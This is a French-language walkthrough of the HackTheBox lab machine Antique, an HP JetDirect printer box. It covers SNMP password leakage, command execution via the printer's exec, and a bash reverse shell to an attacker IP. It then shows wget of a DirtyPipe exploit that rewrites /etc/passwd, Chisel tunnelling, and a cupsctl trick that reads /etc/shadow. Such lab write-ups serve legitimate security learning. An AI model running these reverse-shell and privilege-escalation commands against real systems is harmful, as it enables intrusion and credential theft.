---
description: >-
  Antique HackTheBox Easy Linux machine writeup covering SNMP enumeration, Network Printer Abuse, CUPS Administration exploitation (ErrorLog), and (DirtyPipe) [CVE-2022-0847], with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Antique HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/400" %}

{% hint style="warning" %}
Skills:

* SNMP Enumeration
* Network Printer Abuse
* CUPS Administration Exploitation (ErrorLog)
* EXTRA -> (DirtyPipe) \[CVE-2022-0847]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap

<figure><img src="../../../.gitbook/assets/image (2497).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2498).png" alt="" width="563"><figcaption></figcaption></figure>

### Scan TCP:

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv -min-rate 5000 10.10.11.107 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{DEF431B0-F0DE-4462-AC3C-38F8E3C217B6}.png" alt="" width="563"><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (23,7777)

<figure><img src="../../../.gitbook/assets/image (2499).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p23,7777 10.10.11.107 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{4FA11160-124B-400F-8E4E-560E50363192}.png" alt=""><figcaption></figcaption></figure>

### Scan UDP:

**Recherche des ports ouverts avec Nmap :**

Nous effectuons également un scan sur les ports UDP avec **Nmap** :

```bash
nmap -sU --open -vvv -n 10.10.11.107 -oG allPortsUDP
```

Nous extrayons à nouveau les résultats avec `extractPorts`, et nous observons l'ouverture du port **161**, utilisé par SNMP.:

<figure><img src="../../../.gitbook/assets/image (2500).png" alt=""><figcaption></figcaption></figure>

## Exploration des Services

### Port 23 (Telnet) – HP JetDirect

Lors de la tentative de connexion sur le port **23** via **Telnet**, nous rencontrons un service HP JetDirect qui nous demande un mot de passe. Nous pouvons tenter de nous connecter avec :

```bash
nc -vn 10.10.11.107 23
```

<figure><img src="../../../.gitbook/assets/{9974315B-23AA-4C6D-8235-D3369DFB8570}.png" alt="" width="563"><figcaption></figcaption></figure>

### Port 161 (SNMP)

{% embed url="https://book.hacktricks.xyz/network-services-pentesting/pentesting-snmp" %}

Nous utilisons **snmpbulkwalk** pour énumérer les services SNMP exposés sur le port **161** :

```bash
snmpbulkwalk -c public -v2c 10.10.11.107 .
```

<figure><img src="../../../.gitbook/assets/{B7A3614E-949F-40F7-9819-8BBE2AFDD2AA}.png" alt=""><figcaption></figcaption></figure>

```bash
50 40 73 73 77 30 72 64 40 31 32 33 21 21 31 32 33 1 3 9 17 18 19 22 23 25 26 27 30 31 33 34 35 37 38 39 42 43 49 50 51 54 57 58 61 65 74 75 79 82 83 86 90 91 94 95 98 103 106 111 114 115 119 122 123 126 130 131 134 135
```

Cela nous donne une chaîne de caractères hexadécimale que nous convertissons en ASCII pour en obtenir le contenu lisible :

{% code overflow="wrap" %}
```bash
echo "50 40 73 73 77 30 72 64 40 31 32 33 21 21 31 32 33 1 3 9 17 18 19 22 23 25 26 27 30 31 33 34 35 37 38 39 42 43 49 50 51 54 57 58 61 65 74 75 79 82 83 86 90 91 94 95 98 103 106 111 114 115 119 122 123 126 130 131 134 135" | xxd -ps -r
```
{% endcode %}

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/{3C9FCEF8-EF3C-44F5-A74E-144C7CB7B5DB}.png" alt=""><figcaption></figcaption></figure></div>

Cette chaîne contient des informations intéressantes, mais rien d'immédiatement utile pour l'exploitation.

```bash
nc -vn 10.10.11.107 23
P@ssw0rd@123!!123
```

<figure><img src="../../../.gitbook/assets/{6F1E205F-49A7-4CA9-A25C-5F8CE6E9A5C5}.png" alt=""><figcaption></figcaption></figure>

En tentant d'injecter une chaîne comme mot de passe sur le port 23 (JetDirect), nous utilisons des tentatives telles que :

```bash
P@ssw0rd@123!!123
```

<figure><img src="../../../.gitbook/assets/{C99DCBB5-30B6-45C0-8AE4-DE80AEEE0C5D}.png" alt=""><figcaption></figcaption></figure>

## Network Printer Abuse

Nous avons détecté qu'il est possible d'exécuter des commandes à travers l'imprimante réseau. L'exploitation de cette vulnérabilité repose sur la commande `exec` qui permet d'injecter des commandes à distance. Par exemple :

```bash
exec id
```

<figure><img src="../../../.gitbook/assets/image (2501).png" alt=""><figcaption></figcaption></figure>

Cela renvoie les informations d'identification système et permet l'exécution d'autres commandes.

**Reverse Shell**

Nous établissons une reverse shell en utilisant **nc** sur le port **443** de la machine attaquante :

```bash
nc -nvlp 443
```

```bash
exec bash -c "bash -i >& /dev/tcp/10.10.14.4/443 0>&1" 
```

<figure><img src="../../../.gitbook/assets/image (2502).png" alt=""><figcaption></figcaption></figure>

Ensuite, nous manipulons la session shell pour obtenir un meilleur contrôle :

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :) <a href="#cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable" id="cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable"></a>

<figure><img src="../../../.gitbook/assets/{C9056F09-01CC-4112-AD5B-C8545FBBDE24}.png" alt="" width="561"><figcaption></figcaption></figure>

## Privilege Escalation

## 1. Exploitation DirtyPipe

{% embed url="https://github.com/Arinerron/CVE-2022-0847-DirtyPipe-Exploit" %}

Nous avons vérifié si la machine était vulnérable à l'exploitation DirtyPipe, un bug qui permet de modifier les fichiers système en cours d'exécution. Nous avons trouvé que la machine disposait de **gcc**, un compilateur C, disponible à l'emplacement `/usr/bin/gcc`.

```bash
lp@antique:/home/lp$ which gcc
/usr/bin/gcc
```

Ensuite, nous avons utilisé **Python3** pour transférer l'exploit depuis notre machine locale vers la machine cible. Sur notre machine locale, nous avons lancé un serveur HTTP pour héberger l'exploit :

```bash
python3 -m http.server
```

Sur la machine victime, nous avons téléchargé l'exploit :

```bash
wget http://10.10.14.4/exploit.c
```

<figure><img src="../../../.gitbook/assets/image (1027).png" alt=""><figcaption></figcaption></figure>

Une fois l'exploit récupéré, nous avons compilé le fichier C avec **gcc** :

```bash
gcc exploit.c -o exploit
```

{% hint style="info" %}
L'exploit modifie le fichier `/etc/passwd` en injectant un hash de mot de passe, et ajoute un utilisateur `aaron` avec un mot de passe spécifique, le tout pour permettre une élévation de privilèges.
{% endhint %}

<figure><img src="../../../.gitbook/assets/{05D94990-84EC-461B-BE38-3349B04D7B5F}.png" alt=""><figcaption></figcaption></figure>

Finalement, il suffit d'exécuter le script :

```bash
./exploit
```

Cela nous permet d'obtenir un accès **`root`** à la machine

<figure><img src="../../../.gitbook/assets/image (1028).png" alt=""><figcaption></figcaption></figure>

## 2. Redirection de Port avec Chisel

En inspectant les ports ouverts sur la machine cible, nous avons trouvé le port **631** (utilisé par CUPS). En utilisant la commande suivante, nous avons confirmé la présence d'un service CUPS :

```bash
netstat -nat
```

Le service CUPS est en version **1.6.1** et nous avons identifié qu'il pourrait être vulnérable. Pour rediriger ce port, nous avons utilisé **Chisel**, un outil de tunneling.

<figure><img src="../../../.gitbook/assets/image (1030).png" alt=""><figcaption></figcaption></figure>

Nous avons d'abord compilé Chisel sur notre machine locale :

{% embed url="https://github.com/jpillora/chisel" %}

```bash
go build -ldflags "-s -w" .
upx chisel
```

Ensuite, nous avons transféré l'exécutable Chisel vers la machine victime via un serveur HTTP Python3 :

```bash
python3 -m http.server 8080
wget http://10.10.14.4:8080/chisel
```

<figure><img src="../../../.gitbook/assets/image (1031).png" alt=""><figcaption></figcaption></figure>

Sur notre machine, nous avons démarré le serveur Chisel :

```bash
chisel server -p 8888 -reverse
```

Puis, sur la machine victime, nous avons configuré le client Chisel pour rediriger le port 631 vers notre machine locale :

```bash
./chisel client 10.10.14.4:8888 R:631:127.0.0.1:631
```

<figure><img src="../../../.gitbook/assets/{78AE4EC8-73DD-4E47-A1AE-8ED8C621C126}.png" alt="" width="563"><figcaption></figcaption></figure>

Cela nous permet d'accéder à l'interface web CUPS de la machine cible via un tunnel sécurisé.

### Exploitation Vulnerability CUPS 1.6.1

{% embed url="https://github.com/rapid7/metasploit-framework/blob/master/modules/post/multi/escalate/cups_root_file_read.rb" %}

En utilisant **cupsctl**, nous avons modifié la configuration du service **CUPS** pour rediriger le fichier **ErrorLog** vers un fichier sensible, comme **/etc/shadow**. Cela permet de lire ce fichier en tant que root via l'interface web de CUPS.

Commande pour modifier la configuration :

```bash
cupsctl ErrorLog=/etc/shadow
```

Nous avons ensuite accédé à l'interface web de CUPS en visitant l'URL suivante sur le serveur CUPS via notre tunnel:

Cela a permis de visualiser le contenu du fichier **/etc/shadow** et d'obtenir le flag `root.txt`.

<figure><img src="../../../.gitbook/assets/image (1032).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (1029).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{B5465363-AF5E-4CF7-A109-2592326FEAAD}.png" alt="" width="520"><figcaption></figcaption></figure>
